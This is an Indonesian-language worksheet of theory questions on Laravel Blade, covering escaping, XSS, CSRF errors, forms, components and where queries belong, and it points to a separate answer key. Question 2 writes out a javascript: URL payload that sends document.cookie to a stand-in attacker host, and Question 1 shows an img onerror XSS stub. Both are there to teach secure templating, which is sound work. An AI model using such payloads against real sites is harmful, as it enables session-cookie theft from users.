# Soal Teori: Blade

Kerjakan di kertas, lalu cocokkan dengan [kunci jawaban](kunci-jawaban.md).

---

## Soal 1: Apa yang tampil?

Seorang anggota mengisi nama: `<b>Rina</b>`.

```blade
<p>{{ $member->name }}</p>
<p>{!! $member->name !!}</p>
```

Apa yang dilihat pengunjung di masing-masing baris? Mana yang aman kalau namanya berisi
`<img src=x onerror="...">`?

## Soal 2: Escape tidak cukup

```blade
<a href="{{ $member->instagram_url }}">Instagram</a>
```

Penyerang mengisi `instagram_url` dengan `javascript:fetch('https://jahat.test?c='+document.cookie)`.
Apakah `{{ }}` mencegahnya? Kenapa? Apa perbaikannya?

## Soal 3: Data ke JavaScript

Kamu ingin memakai data `$loans` (koleksi peminjaman) di grafik JavaScript. Tulis cara yang aman.

## Soal 4: Error 419

Form tambah buku selalu menghasilkan halaman "419 Page Expired". Apa yang kemungkinan terlupa? Apa
gunanya?

## Soal 5: Form edit

Lengkapi form edit anggota berikut supaya: dikirim sebagai `PUT`, isian `name` terisi nilai lama
(atau isian terakhir kalau validasi gagal), dan error untuk `name` tampil di bawahnya.

```blade
<form method="POST" action="{{ route('members.update', $member) }}">
    ...
    <input name="name" value="...">
    ...
    <button>Simpan</button>
</form>
```

## Soal 6: Komponen

Tulis komponen `<x-badge-status :status="$loan->status" />` yang menampilkan
`<span class="badge">...</span>` berisi status. Di file mana komponen itu disimpan?

## Soal 7: Di mana query-nya?

```blade
@foreach (\App\Models\Book::where('stock', '>', 0)->get() as $book)
```

Apa yang salah dengan menulis query di Blade?
